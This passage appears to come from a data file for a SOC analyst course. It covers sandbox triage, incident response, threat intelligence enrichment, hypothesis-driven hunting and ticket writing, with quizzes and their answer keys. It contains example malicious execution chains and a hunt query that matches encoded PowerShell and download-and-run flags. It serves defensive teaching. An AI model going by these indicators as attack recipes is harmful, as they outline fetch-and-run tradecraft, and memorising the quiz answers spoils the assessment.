          { ul: ["<strong>1. Process tree</strong>: what started what. The first three levels tell you the execution chain.", "<strong>2. Network</strong>: DNS queries, HTTP requests, and any host that is not a known CDN or update service.", "<strong>3. Dropped files</strong>: paths and hashes, especially anything in AppData, Temp or ProgramData.", "<strong>4. Persistence</strong>: Run keys, services, scheduled tasks the sample created.", "<strong>5. ATT&CK mapping</strong>: the platform's own tags, useful as a checklist rather than a verdict."] },
          { code: "# the shape of a verdict\nExecution:  invoice.docm -> powershell -enc -> rundll32\nDropped:    %APPDATA%\\\\svchost.exe (sha256 4f1c...)\nNetwork:    dns lookup update.microsoft-cdn.example (first seen)\nPersistence: HKCU\\\\...\\\\Run\\\\WinUpdate = %APPDATA%\\\\svchost.exe\nVerdict:    malicious, isolate host, block domain" },
          { callout: { eyebrow: "What you ignore", p: "Screenshots of a desktop, the sandbox's own score, and the family guess. None of them are evidence you can put in a ticket." } }
        ]),
        L("Malicious documents and macros", "Reading", 11, [
          { p: "An Office document that runs code is the most common initial access in the alert families you will see. The report shows Word spawning a shell, and the document is the delivery mechanism." },
          { p: "What to record: the document hash, the macro's first action (usually a download), the URL it fetched, and what ran next. That chain is the ticket." },
          { p: "Password-protected archives and documents are used to defeat scanning. If the body contains a password, the attachment is suspicious by design." }
        ]),
        L("Packing and obfuscation signals", "Reading", 9, [
          { p: "Packed malware is compressed or encrypted with a stub that unpacks it at runtime. The signals are small imports, high entropy, few readable strings, and a section name that does not look normal." },
          { p: "Obfuscation is the script version: base64, string concatenation, character codes. In PowerShell, a long -enc blob is the common one, and decoding it is usually enough to see the intent." },
          { p: "Neither is proof on its own. Legitimate installers pack too. What matters is the behaviour after unpacking, which is why the sandbox report is the source you read." }
        ]),
        L("The containment decision", "Reading", 10, [
          { p: "The report exists to support one decision: does this host get isolated. The criteria are simple and you should be able to state them." },
          { ul: ["<strong>Isolate now</strong>: active C2, credential access, lateral movement attempts, ransomware behaviour.", "<strong>Investigate first</strong>: a single failed download, no execution, no persistence.", "<strong>Close as benign</strong>: the hash is a known installer and the behaviour matches the vendor's documentation."] },
          { p: "Whatever you choose, write the reasoning. 'Isolated because the sample beaconed to a first-seen host every 60 seconds' is a decision someone can review. 'Isolated' alone is not." }
        ]),
        L("Three reports, three verdicts", "Practice", 20, [
          { p: "Three public sandbox reports from Hybrid Analysis or any.run. For each: extract the indicators, decide containment, and write an escalation note in five lines." },
          { p: "One should be clearly malicious, one ambiguous, one benign. The ambiguous one is the point: that is where the reasoning has to be explicit." }
        ])
      ],
      practical: { slug: "sandbox-triage", title: "Three reports, three verdicts", min: 70, xp: 180, brief: "Three public sandbox reports. Extract the indicators, decide containment, and write an escalation note for each.", steps: [{ t: "Read the process tree", s: "What started what" }, { t: "Pull the network indicators", s: "Hosts and ports" }, { t: "Map to ATT&CK", s: "Which techniques" }, { t: "Decide containment", s: "And justify it" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Scope", q: "What are the four questions an L1 answers from a sandbox report?", opts: ["Family, actor, campaign, motivation", "What it did, what it touched, where it connected, does the host need isolating", "Hash, size, type, date", "CVSS, EPSS, KEV, risk"], a: 1, why: "Behaviour, artefacts, network, containment. Attribution is not the L1 job." },
          { cat: "Hashes", q: "What does a matching hash prove?", opts: ["The file is malicious", "The bytes are identical to a known sample", "The sender is known", "The file was executed"], a: 1, why: "Identity, not intent. And no match is not proof of safety." },
          { cat: "Hashes", q: "Why do hash blocklists age badly?", opts: ["They are slow", "One byte change produces a new hash", "They expire", "They need a licence"], a: 1, why: "That is why behaviour-level detection outlives indicator blocks." },
          { cat: "Analysis", q: "Which type of analysis produces the process tree?", opts: ["Static", "Dynamic", "Hashing", "YARA"], a: 1, why: "Dynamic runs the sample and records behaviour. Static reads the file without running it." },
          { cat: "Analysis", q: "A sandbox report shows no activity. What can you conclude?", opts: ["The sample is safe", "Nothing definitive; the sample may detect the sandbox", "The hash is wrong", "The report failed"], a: 1, why: "Sandbox-aware malware behaves differently or not at all inside a sandbox." },
          { cat: "Reports", q: "Which part of a report should you read first?", opts: ["The screenshot", "The process tree", "The family name", "The sandbox score"], a: 1, why: "The process tree gives the execution chain, which frames everything else." },
          { cat: "Reports", q: "Which of these is noise in a ticket?", opts: ["Dropped file hash", "DNS lookup to a first-seen domain", "The sandbox's own threat score", "Registry Run key created"], a: 2, why: "Scores and family guesses are not evidence. Behaviour and artefacts are." },
          { cat: "Documents", q: "Which chain is a malicious document execution?", opts: ["explorer -> chrome", "winword -> powershell -enc -> rundll32", "svchost -> lsass", "services -> spoolsv"], a: 1, why: "Document, encoded shell, then a loader. That is the macro delivery pattern." },
          { cat: "Obfuscation", q: "Which signal suggests a packed binary?", opts: ["Many readable strings", "High entropy and few imports", "A valid signature", "A large file size"], a: 1, why: "Packing compresses or encrypts the payload, leaving little readable and few imports for the stub." },
          { cat: "Containment", q: "What justifies immediate isolation?", opts: ["Any alert at all", "Active C2, credential access or lateral movement attempts", "A suspicious filename", "A user report"], a: 1, why: "Isolate when the behaviour is already causing damage or spreading. Otherwise investigate first." }
        ]
      }
    },

    {
      num: 16, id: "m16", slug: "incident-response", phase: 4, hours: 10,
      title: "Incident response process and evidence",
      blurb: "NIST 800-61 in practice, order of volatility, and a full report written from your M13 timeline.",
      guide: "This is where the paperwork gets you trusted. It is also the easiest part to do well.",
      lessons: [
        L("NIST 800-61 in practice", "Reading", 12, [
          { p: "Four phases: preparation, detection and analysis, containment eradication and recovery, post-incident activity. It reads like bureaucracy until you are in an incident and need to know what to do next." },
          { ul: ["<strong>Preparation</strong>: the lab, the snapshots, the contact list, the playbooks. Boring until it is 2am.", "<strong>Detection and analysis</strong>: what you have been doing since M1. Confirm, scope, decide.", "<strong>Containment, eradication, recovery</strong>: stop the spread, remove the cause, restore service, in that order.", "<strong>Post-incident</strong>: what happened, what would have caught it sooner, what to change."] },
          { p: "The phase people skip is post-incident, which is exactly the phase that stops the next one. A one-page write-up with two concrete changes beats a perfect timeline nobody reads." },
          { callout: { eyebrow: "The one thing to remember", p: "Containment before eradication. Stop the bleeding before you go looking for the knife." } }
        ]),
        L("Severity and escalation", "Reading", 10, [
          { p: "Severity decides who gets woken up. The matrix is usually: impact times confidence. A confirmed compromise of a domain controller is critical; a single failed phish with no click is low." },
          { ul: ["<strong>Critical</strong>: domain admin compromise, ransomware execution, data leaving in volume.", "<strong>High</strong>: confirmed malware execution, credential dumping, lateral movement.", "<strong>Medium</strong>: suspicious activity with no confirmation, single host, contained.", "<strong>Low</strong>: policy violation, failed attempt, scanner noise."] },
          { p: "Escalation is not a failure. Escalating early with a clear note costs your lead two minutes; escalating late costs the organisation a day." }
        ]),
        L("Order of volatility", "Reading", 10, [
          { p: "Evidence disappears in a predictable order, so you collect in that order. Registers and memory go first, then network state, then running processes, then disk, then backups and logs held elsewhere." },
          { code: "# most volatile first\n1. CPU registers, cache\n2. memory (RAM)\n3. network connections, ARP cache\n4. running processes\n5. disk\n6. remote logs and backups" },
          { p: "For an L1 the practical consequence: do not reboot. A reboot destroys memory and half your evidence, and it is the first thing an inexperienced responder does to 'fix' a machine." }
        ]),
        L("Hashing and chain of custody", "Reading", 11, [
          { p: "A hash proves the evidence you have now is the evidence you collected then. Chain of custody proves nobody else touched it in between. Together they are what make a finding defensible." },
          { code: "# hash on collection\nsha256sum evidence.E01 > evidence.E01.sha256\n\n# the custody sheet: one row per handoff\nitem | hash | collected by | date | from | to | reason" },
          { p: "If the hash does not match, the evidence is worthless in a formal process. If the custody sheet has a gap, it is arguable. Both are cheap to do properly and impossible to reconstruct later." }
        ]),
        L("Evidence types", "Reading", 10, [
          { p: "Three categories, and knowing which you have changes what you can claim." },
          { ul: ["<strong>Best evidence</strong>: the original, unaltered artefact. The disk image, the original log file.", "<strong>Corroborative</strong>: independent evidence that supports the same conclusion. Two log sources showing the same event.", "<strong>Indirect</strong>: evidence that supports an inference but not the fact. A user saying they did not click, when the log says the document opened."] },
          { p: "A report built only on indirect evidence is a hypothesis. Say so." }
        ]),
        L("What an L1 may and may not do", "Reading", 9, [
          { p: "Your authority is bounded, and knowing the boundary protects you. An L1 typically may: triage, gather evidence read-only, isolate a host under the playbook, escalate." },
          { p: "An L1 typically may not: delete files on a victim host, reimage without authorisation, contact the attacker, or promise a client anything about scope. Those are decisions above your pay grade, and doing them without authority turns an incident into a liability." },
          { callout: { eyebrow: "The safe default", p: "Collect, document, escalate. When in doubt, ask before you change anything on the host." } }
        ]),
        L("Tabletop a ransomware scenario", "Practice", 25, [
          { p: "Walk a ransomware scenario on paper: a file server starts renaming files, the backup share is reachable, and the user who reported it is on the same subnet." },
          { p: "Write down, in order: what you check first, who you tell, what you isolate, what you do not touch, and what the recovery path is. Then compare it with the playbook." },
          { p: "The point is not the answer, it is discovering which question you cannot answer at 3am." }
        ]),
        L("Write the report", "Practice", 25, [
          { p: "Take your M13 timeline and write a full incident report: summary, timeline, evidence, root cause, containment recommendation, lessons." },
          { p: "Two pages maximum. Every claim traceable to a log line or a hash, and every gap stated as a gap." },
          { p: "This is portfolio artefact four, and it is the one hiring managers actually read." }
        ])
      ],
      practical: { slug: "ir-report", title: "The full incident report", min: 90, xp: 240, brief: "Tabletop a ransomware scenario, then write a full incident report from the M13 timeline with a chain-of-custody sheet and hashed evidence.", steps: [{ t: "Run the tabletop", s: "30 minutes, timed" }, { t: "Assemble the timeline", s: "From M13" }, { t: "Hash the evidence", s: "And record custody" }, { t: "Write the report", s: "Findings and containment" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Process", q: "What is the correct order of the response phases?", opts: ["Eradicate, contain, detect", "Prepare, detect and analyse, contain/eradicate/recover, post-incident", "Detect, report, close", "Contain, detect, recover"], a: 1, why: "NIST 800-61. Containment comes before eradication so the spread stops first." },
          { cat: "Process", q: "Why is post-incident activity the most valuable phase?", opts: ["It is the shortest", "It is where you decide what would have caught it sooner", "It closes the ticket", "It is required by law"], a: 1, why: "It is the only phase that changes the next incident." },
          { cat: "Severity", q: "Which is the clearest critical severity?", opts: ["One failed phish attempt", "Domain admin compromise", "A scanner hitting the web server", "A user sharing a password with a colleague"], a: 1, why: "Domain admin means the whole estate is in scope." },
          { cat: "Volatility", q: "Which evidence is most volatile?", opts: ["Disk contents", "Memory contents", "Backup tapes", "Remote logs"], a: 1, why: "Memory goes first. A reboot destroys it, which is why you never reboot a suspect host." },
          { cat: "Volatility", q: "Why should an L1 not reboot a suspected host?", opts: ["It takes too long", "It destroys memory-resident evidence", "It voids the warranty", "It changes the IP"], a: 1, why: "RAM holds the process, network and credential evidence you cannot recover later." },
          { cat: "Evidence", q: "What does a hash of an evidence file prove?", opts: ["The evidence is relevant", "The file is unchanged since collection", "The file is authentic in court", "The attacker is identified"], a: 1, why: "Integrity, not relevance. Chain of custody covers who handled it." },
          { cat: "Evidence", q: "What does a chain-of-custody sheet record?", opts: ["The malware family", "Every handoff of the evidence: who, when, why", "The severity", "The timeline"], a: 1, why: "It proves nobody had an opportunity to alter the evidence." },
          { cat: "Evidence", q: "Two independent log sources showing the same event is what kind of evidence?", opts: ["Best", "Corroborative", "Indirect", "Circumstantial"], a: 1, why: "Corroborative evidence supports the same conclusion from another angle." },
          { cat: "Authority", q: "Which action is outside an L1's authority?", opts: ["Isolating a host per the playbook", "Reimaging a victim machine without authorisation", "Writing a triage note", "Escalating to L2"], a: 1, why: "Destructive action on a host needs authority above L1. Doing it anyway creates liability." },
          { cat: "Reports", q: "What must every claim in an incident report have?", opts: ["A severity score", "A traceable source: a log line or a hash", "A named attacker", "An estimate"], a: 1, why: "Untraceable claims turn a report into an opinion." }
        ]
      }
    },

    {
      num: 17, id: "m17", slug: "threat-intel", phase: 4, hours: 6,
      title: "Threat intelligence in triage",
      blurb: "VirusTotal, AbuseIPDB, URLhaus, OTX. Enrich ten indicators and write the decision table.",
      guide: "Attribution is not your job at L1. Enrichment is.",
      lessons: [
        L("Indicator vs behaviour", "Reading", 10, [
          { p: "An indicator is a fact about one instance: this IP, this hash, this domain. A behaviour is a pattern that survives the instance changing. Indicators expire in days; behaviour lasts until the attacker changes how they work." },
          { p: "Triage needs both. The indicator tells you whether this exact thing is known bad. The behaviour tells you whether it is bad even though nobody has seen it before." },
          { callout: { eyebrow: "The one thing to remember", p: "An indicator with no hits is not clean, it is unknown. Say unknown." } }
        ]),
        L("Tactical vs strategic intelligence", "Reading", 9, [
          { p: "Tactical intelligence is for the ticket: this IP, this hash, this domain, and whether it is bad. Strategic intelligence is for the decision: which sectors are being targeted, what the campaigns look like this quarter." },
          { p: "At L1 you consume tactical intelligence all day and strategic intelligence almost never. Knowing which you are being handed stops you trying to answer a strategic question with a VirusTotal lookup." }
        ]),
        L("The enrichment workflow", "Reading", 11, [
          { p: "Enrichment is turning one indicator into a decision. The workflow is always the same four steps, and skipping one is how you block a CDN." },
          { code: "# the four steps\n1. what is it?        ip / domain / hash / url\n2. who says so?       VT, AbuseIPDB, URLhaus, OTX, and how many engines\n3. what is the context? first seen, last seen, who else talks to it\n4. so what?           block, escalate, ignore - and write the reason" },
          { p: "Step three is the one people skip. An IP with 40 malicious votes that your own estate has been talking to for a year is either a false positive or a long-standing compromise, and those are very different conclusions." }
        ]),
        L("Confidence and false flags", "Reading", 10, [
          { p: "A detection ratio is not a verdict. Three engines flagging a file can be three engines with a heuristic; forty flagging it is different. And a clean result on a brand-new sample means nothing at all." },
          { ul: ["<strong>Shared infrastructure</strong>: hosting providers, CDNs and cloud ranges host both good and bad.", "<strong>Fresh domains</strong>: no reputation yet, which looks clean.", "<strong>Signed malware</strong>: a valid certificate proves the binary was signed, not that it is safe.", "<strong>False attribution</strong>: an IP used by an actor today may be a compromised server tomorrow."] },
          { p: "State confidence explicitly in the ticket: high, medium, low, and why. 'Medium: 12 of 70 engines, domain registered four days ago' is a defensible sentence." }
        ]),
        L("Why attribution is not your job", "Reading", 8, [
          { p: "Naming the actor is the least reliable and most political part of intelligence work. At L1 it is also irrelevant: the response to a beacon is the same whoever owns it." },
          { p: "What you do instead: describe the behaviour, the indicators, and the impact. If someone above you needs attribution, they will ask an intelligence team with sources you do not have." }
        ]),
        L("Enrich ten indicators", "Practice", 18, [
          { p: "Ten indicators across four sources, then a decision table: block, escalate, or ignore, with the reasoning written down for each." },
          { p: "Then feed two of them into a Wazuh CDB list, so the decision becomes a detection rather than a note." },
          { p: "Keep the table. It is the artefact, and it is what a reviewer will judge you on." }
        ])
      ],
      practical: { slug: "enrich", title: "Ten indicators, one decision table", min: 60, xp: 160, brief: "Enrich ten indicators across four sources, build a block, escalate or ignore table with the reasoning written down, and feed two into a Wazuh CDB list.", steps: [{ t: "Enrich ten indicators", s: "Four sources" }, { t: "Write the decision table", s: "Block, escalate, ignore" }, { t: "Feed two into Wazuh", s: "CDB list" }, { t: "Justify the calls", s: "One line each" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Basics", q: "What is the difference between an indicator and a behaviour?", opts: ["Nothing", "An indicator is one instance; a behaviour is a pattern that survives the instance changing", "An indicator is always malicious", "A behaviour is a type of hash"], a: 1, why: "Indicators expire quickly. Behaviours last until the attacker changes how they work." },
          { cat: "Basics", q: "An indicator returns no hits anywhere. What can you conclude?", opts: ["It is clean", "It is unknown, which is not the same thing", "It is malicious", "The lookup failed"], a: 1, why: "Absence of reputation is not evidence of safety, especially for new infrastructure." },
          { cat: "Types", q: "Which is tactical intelligence?", opts: ["A quarterly report on targeting by sector", "An IP address with a malicious verdict", "A prediction about next year's campaigns", "A policy recommendation"], a: 1, why: "Tactical is per-indicator and per-ticket. Strategic is for decisions above the queue." },
          { cat: "Workflow", q: "Which step of enrichment is most often skipped?", opts: ["Identifying the type", "Checking reputation", "Checking context: first seen, who else talks to it", "Writing the decision"], a: 2, why: "Context is what separates a false positive from a long-standing compromise." },
          { cat: "Workflow", q: "Your own estate has talked to a 'malicious' IP for a year. What does that suggest?", opts: ["The intel is wrong or the estate is compromised", "Nothing", "The IP is safe", "The SIEM is broken"], a: 0, why: "Both are plausible, and they are very different conclusions. That is why context comes before the verdict." },
          { cat: "Confidence", q: "Three of seventy engines flag a file. How should you describe it?", opts: ["Malicious", "Low confidence, likely heuristic; investigate further", "Clean", "Unknown"], a: 1, why: "A low detection ratio needs corroboration before it becomes a verdict." },
          { cat: "Confidence", q: "Why is a freshly registered domain hard to judge?", opts: ["It is always malicious", "It has no reputation history, which looks clean", "It cannot be resolved", "It is encrypted"], a: 1, why: "New domains are the standard phishing and C2 choice precisely because they are unrated." },
          { cat: "Confidence", q: "What does a valid code-signing certificate prove?", opts: ["The binary is safe", "The binary was signed by the certificate holder", "The binary is unsigned", "The vendor audited the code"], a: 1, why: "Signing proves origin, not intent. Signed malware exists." },
          { cat: "Attribution", q: "Why is attribution not an L1 task?", opts: ["It is illegal", "It is unreliable and does not change the response", "It needs a licence", "It is too slow"], a: 1, why: "The response to a beacon is the same whoever owns it, and attribution needs sources you do not have." },
          { cat: "Output", q: "What makes a good decision table entry?", opts: ["The verdict only", "The indicator, the sources, the confidence, the decision and the reason", "The hash only", "A severity score"], a: 1, why: "A reviewer needs the reasoning, not just the call." }
        ]
      }
    },

    {
      num: 18, id: "m18", slug: "threat-hunting", phase: 4, hours: 8,
      title: "Threat hunting and purple teaming",
      blurb: "One hypothesis, hunted properly, then the technique run to prove the hunt catches it.",
      guide: "A hunt with no hypothesis is just scrolling. Pick one and write it down.",
      lessons: [
        L("Hypothesis-driven hunting", "Reading", 11, [
          { p: "A hunt starts with a sentence you can be wrong about. Not a tool, not a dashboard: a claim about your estate that is either true or false. If you cannot write the sentence, you are browsing, and browsing has no end and no result." },
          { p: "The shape is always the same: because of X, an attacker would do Y, which would show up in Z, and if it happened in the last N days I should see this. Each part has a job. X is your reason to look. Y is the technique. Z is the data source that would record it. N is the window." },
          { code: "# a hypothesis you can test\nBECAUSE  we run scheduled tasks for backup agents on 40 hosts\nAN ATTACKER WOULD create a scheduled task with a random name pointing at a\n           user-writable path, to survive a reboot\nWHICH WOULD SHOW in Sysmon Event ID 1 (schtasks.exe with /create) and\n           Security 4698 on the domain controllers\nIN THE LAST 7 DAYS\nSO I expect under 5 new task names outside the backup pattern" },
          { callout: { eyebrow: "The one thing to remember", p: "A hunt ends with a number, not a feeling. Ten thousand events reviewed, two suspicious, zero confirmed, is a result. 'I looked around' is not." } }
        ]),
        L("Hunting the ATT&CK gaps", "Reading", 10, [
          { p: "The heat map tells you where to look next. Take your detections, map each to a technique, and the empty cells are the hunt menu. Empty because you have no visibility is a different problem from empty because you have no rule, and it is worth labelling which." },
          { p: "Prioritise by what your environment makes likely. A Windows estate with RDP exposed to the internet should hunt remote services before it hunts firmware. An estate running container workloads should hunt the container techniques first." },
          { code: "index=sysmon EventCode=1\n| eval cmd = lower(CommandLine)\n| search cmd=\"*\\\\appdata\\\\*\" AND (cmd=\"*-enc*\" OR cmd=\"*-nop*\" OR cmd=\"*downloadstring*\")\n| stats count values(cmd) as commands by Computer, User, ParentImage\n| where count < 3\n| sort - count" },
          { p: "That query hunts for PowerShell run from user-writable paths with the flags attackers like. The `where count < 3` is deliberate: common patterns get filtered, rare ones get read. Rarity is the ranking, not the verdict." }
        ]),
        L("Assume breach", "Reading", 9, [
          { p: "Assume-breach hunting asks: if something is already in here, where would it be hiding and what would it be doing? It is the opposite of alert-driven work, which assumes the alert you were given is the whole story." },
          { ul: ["<strong>Persistence</strong>: scheduled tasks, services, run keys, cron, systemd units, WMI subscriptions.", "<strong>Credentials</strong>: LSASS access, kerberoasting, dumped browser stores, SSH keys in home directories.", "<strong>Lateral movement</strong>: new admin sessions, SMB to hosts a user never touches, PsExec-style service creation.", "<strong>Exfiltration</strong>: outbound volume to a single host, DNS to a domain registered last month, uploads at 3am."] },
          { p: "The output of an assume-breach hunt is a list of things you cannot explain, each with an owner to ask. Unexplained is the finding. Malicious is only one of the reasons a thing is unexplained." }
        ]),
        L("How purple teams verify coverage", "Reading", 11, [
          { p: "A hunt you have never tested is a guess about your own coverage. Purple teaming closes that loop: the red side runs one known technique, the blue side checks whether the hunt or the detection fires, and whichever end is wrong gets fixed." },
          { p: "Teams do that with technique-emulation tools such as Atomic Red Team, which runs one small test per technique, or Caldera, which runs a chain of them as an operation. In a real SOC it happens on a dedicated range, under a written scope, with a cleanup step, never on a production host." },
          { code: "# what the blue side gets from a purple-team run\nT1053.005 scheduled task\n  executed   10:02:14 on LAB-WIN-01\n  telemetry  Sysmon 1 (schtasks.exe /create), Security 4698\n  hunt found it?        yes / no\n  detection fired?      yes / no\n  gap to close:         rule keyed on a task name we never see" },
          { p: "This course does the verification half against supplied recordings: the same techniques, already executed, with their telemetry shipped as data you can search. You get the loop, and the method that goes with it, without scripting an attack." },
          { callout: { eyebrow: "Scope", p: "Every purple-team run needs a written scope, a range you own, and a cleanup step. On a public course site the red half is described, not scripted." } }
        ]),
        L("Writing a hunt report", "Reading", 10, [
          { p: "The report is the deliverable, not the search. Someone who was not there has to be able to repeat your work, judge your conclusion, and decide what to build next." },
          { ul: ["<strong>Hypothesis</strong>: the sentence, verbatim.", "<strong>Data and window</strong>: which indexes, which hosts, which days, and what was missing.", "<strong>Queries</strong>: the actual text, so it can be re-run.", "<strong>Results</strong>: counts reviewed, counts suspicious, counts confirmed, with the ones you kept.", "<strong>Verdict</strong>: true, false, or inconclusive, said plainly.", "<strong>Follow-ups</strong>: the detection to write, the log source to onboard, the question for a system owner."] },
          { p: "A false hypothesis is a good report. It means you can now say something true about your estate that you could not say before, and you have evidence for it." }
        ]),
        L("Hunting vs monitoring", "Reading", 8, [
          { p: "Monitoring is answering the alerts you already built. Hunting is finding the activity nobody wrote an alert for. Both are necessary and they are not the same job, and confusing them is how a team ends up with no hunts and a growing backlog." },
          { p: "The loop is: hunt something, find a pattern worth catching, turn it into a detection, and let monitoring carry it from then on. Every good detection started as somebody's hunt. If your team only monitors, the detection library never grows." },
          { callout: { eyebrow: "Rule of thumb", p: "If a hunt finds nothing three times in a row with the same hypothesis, the hypothesis is dead. Write a new one, do not run it a fourth time." } }
        ]),
        L("Run the hunt", "Practice", 25, [
          { p: "Hypothesis: persistence via scheduled tasks in the last seven days. Hunt it across Sysmon and Security logs, and write down both results: what you found and what you looked at that came back empty." },
          { p: "Then verify it: replay the supplied recording of the technique, a scheduled task created with a random name pointing at a user-writable path, and check that your hunt finds it. If it does not, fix the query until it does. That loop is the whole skill." },
          { p: "Deliverable is a one-page hunt report with the queries attached." }
        ])
      ],
      practical: { slug: "hunt", title: "Persistence via scheduled tasks", min: 70, xp: 180, brief: "Hunt the hypothesis: persistence via scheduled tasks in the last seven days. Document the negative and positive results, then replay the supplied recording of the technique and prove your hunt catches it.", steps: [{ t: "Write the hypothesis", s: "One sentence" }, { t: "Hunt it", s: "All log sources" }, { t: "Document both results", s: "Negative counts" }, { t: "Verify it catches", s: "Supplied recording" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Basics", q: "What makes a hunt a hunt rather than browsing?", opts: ["Using a SIEM", "A written hypothesis you can be proven wrong about", "Looking for malware", "Working after hours"], a: 1, why: "The hypothesis is the test. Without one there is no result, only activity." },
          { cat: "Basics", q: "A hunt finds nothing at all. What is the correct output?", opts: ["No report, nothing happened", "A report stating the hypothesis was not supported, with the queries and counts", "An incident ticket anyway", "A new detection rule for the technique"], a: 1, why: "A negative result with evidence is a real result, and it is repeatable by someone else." },
          { cat: "ATT&CK", q: "How do you use the ATT&CK heat map to pick a hunt?", opts: ["Hunt the techniques with the most public reporting", "Hunt the empty cells that matter for your environment", "Hunt only techniques with existing detections", "Hunt in alphabetical order"], a: 1, why: "Gaps in coverage, weighted by what your estate makes likely, are the hunt menu." },
          { cat: "ATT&CK", q: "An empty cell on the heat map can mean two different things. Which pair?", opts: ["No visibility, or no detection written", "No attacker interest, or no logs", "Old technique, or new technique", "Wrong tool, or wrong team"], a: 0, why: "Missing data and missing rules need different fixes, so label which one you are looking at." },
          { cat: "Purple team", q: "You replay a recorded technique and your hunt query misses it. What is wrong?", opts: ["The test is invalid", "The hunt query is wrong", "Atomic Red Team is unreliable", "The host was compromised"], a: 1, why: "The recording is known-good activity. If your query cannot see it, the query is the problem." },
          { cat: "Purple team", q: "What must accompany any purple-team run?", opts: ["A written scope, a host you own, and a cleanup step", "A second analyst", "An internet connection", "A signed change request only"], a: 0, why: "Unscoped technique execution on production is an incident you caused." },
          { cat: "Reporting", q: "What does a hunt report need that analysts usually leave out?", opts: ["The tool used", "The queries, the window, and the counts reviewed", "The analyst's opinion of the attacker", "A screenshot of the SIEM"], a: 1, why: "Someone else has to be able to re-run the hunt and reach the same conclusion." },
          { cat: "Reporting", q: "How should the verdict be phrased?", opts: ["Inconclusive but interesting", "True, false, or inconclusive, said plainly", "Requires further investigation", "Suspicious activity detected"], a: 1, why: "Hedged verdicts cannot be acted on. Say which of the three it is." },
          { cat: "Operations", q: "What is the relationship between hunting and monitoring?", opts: ["They are the same job", "Hunts become detections, and monitoring runs them from then on", "Monitoring replaces hunting", "Hunting is only for senior analysts"], a: 1, why: "Every good detection started as a hunt. The loop is how a detection library grows." },
          { cat: "Operations", q: "The same hypothesis has found nothing three times. What next?", opts: ["Run it a fourth time", "Write a new hypothesis", "Escalate to the SOC manager", "Close the hunt programme"], a: 1, why: "A repeatedly empty hypothesis is dead. Time spent re-running it is time not spent on a new question." }
        ]
      }
    },

    {
      num: 19, id: "m19", slug: "soc-operations", phase: 4, hours: 8,
      title: "SOC operations craft",
      blurb: "Tickets, handover, workbooks, the metrics that matter, and where automation actually fits.",
      guide: "The unglamorous module that makes you easy to work with. That is worth more than it sounds.",
      lessons: [
        L("A ticket a manager can read", "Reading", 10, [
          { p: "The ticket is the work. If it is not in the ticket, it did not happen: not the check you ran, not the call you made, not the reason you closed it. Writing for the next reader is the skill, and the next reader is a tired analyst at 3am or an auditor in eight months." },
          { ul: ["<strong>What happened</strong>: one sentence, no jargon, no tool names.", "<strong>What you checked</strong>: the queries, the lookups, the hosts, with results.", "<strong>What you decided</strong>: true positive, false positive, benign true positive, and why.", "<strong>What you did</strong>: contained, escalated, closed, with timestamps.", "<strong>What is open</strong>: anything the next person has to finish."] },
          { code: "# a ticket body that stands on its own\nALERT: PowerShell encoded command on FIN-WS-014, 02:14 UTC\nWHAT:  svchost.exe spawned powershell.exe -enc <base64>\nCHECK: decoded the payload - it writes a run key pointing at C:\\Users\\Public\\a.exe\n       VirusTotal 0/70 on the hash (first submission 02:19 today)\n       no matching Sysmon network events from that host in 24h\nDECIDE: true positive, low confidence on intent, host is likely staged\nDID:    isolated FIN-WS-014 at 02:41, escalated to IR, owner notified\nOPEN:   other hosts with the same run key - search queued" },
          { callout: { eyebrow: "The one thing to remember", p: "A closed ticket with no evidence is worse than an open ticket. The next analyst has to redo your work, and they will not trust the next one you close." } }
        ]),
        L("Escalation and handover notes", "Reading", 10, [
          { p: "Escalation is a handover, not a complaint. The person taking it needs your facts, your uncertainty, and what you already did, in that order. Anything else and they start again from the top." },
          { p: "A good handover note answers four questions: what do I believe, what am I unsure about, what have I already touched, and what do I need from you. Keep it to the facts you would want if you were the one picking it up." },
          { code: "# handover\nBELIEVE:   FIN-WS-014 is staged for persistence, not yet executing\nUNSURE:    whether the run key has fired - no reboot since 02:14\nTOUCHED:   isolated host, no other changes, user informed\nNEED:      IR to image the host before it reboots; you to decide if the\n           user's mailbox needs a look - they clicked a link at 01:50" },
          { p: "Say what you do not know. A handover that hides uncertainty gets the next analyst to a confident wrong conclusion faster, which is worse than no handover at all." }
        ]),
        L("Workbooks and lookups", "Reading", 10, [
          { p: "A workbook is the team's memory: the indicators, the known-good, the quirks of this estate that are not written anywhere else. Without one, every analyst learns the same lessons by making the same mistakes." },
          { ul: ["<strong>Known-good</strong>: the scanners, the backup agent, the vulnerability tool, the noisy admin script.", "<strong>Known-bad</strong>: indicators from confirmed incidents, with dates and a note on whether they are still live.", "<strong>Estate quirks</strong>: which subnet is the lab, which host is the jump box, whose laptop always trips the proxy rule.", "<strong>Contacts</strong>: who to call for which system, including out of hours."] },
          { p: "Keep it dated and keep it reviewed. An undated known-good list becomes a false-negative machine: the exception you granted a year ago is now the thing hiding in plain sight." }
        ]),
        L("The metrics that matter", "Reading", 10, [
          { p: "Most SOC metrics measure the queue, not the work. Ticket count tells you how busy you were. It does not tell you whether the SOC is getting better." },
          { ul: ["<strong>Useful</strong>: detection coverage against the techniques that matter to you, mean time to detect, false-positive ratio per rule, percentage of alerts triaged within SLA, count of detections that came from hunts.", "<strong>Weak</strong>: raw alert volume, tickets closed per analyst, average handle time with no quality measure.", "<strong>Harmful alone</strong>: any metric that rewards closing fast, because it will be gamed by closing fast."] },
          { p: "A rule with a 95% false-positive rate is a rule that trains your analysts to ignore it. Track the ratio per rule and either fix the rule or delete it. Deleting a bad rule is progress you can measure." }
        ]),
        L("SOAR playbooks and where automation fits", "Reading", 10, [
          { p: "Automate the parts that are the same every time: enrich the IP, look up the hash, pull the user's manager, open the ticket, post to the channel. Leave the judgement to a person until the judgement is genuinely mechanical." },
          { code: "# a playbook worth having\non phishing report:\n  extract urls and attachments\n  look up every url and hash\n  check sender domain age and reply-to mismatch\n  attach results to the ticket, set severity by score\n  if all clean and sender is internal -> route to L1 with a note\n  else -> assign to L1 with the enrichment attached" },
          { p: "The failure mode is automating the decision, not the lookup. An automated close that is wrong costs more than an analyst's ten minutes, because nobody reviews it and the same mistake repeats silently." },
          { callout: { eyebrow: "Test", p: "Every playbook needs a known-bad sample it must escalate and a known-good sample it must not. If you cannot test it, do not automate it." } }
        ]),
        L("How AI-assisted triage fails", "Reading", 9, [
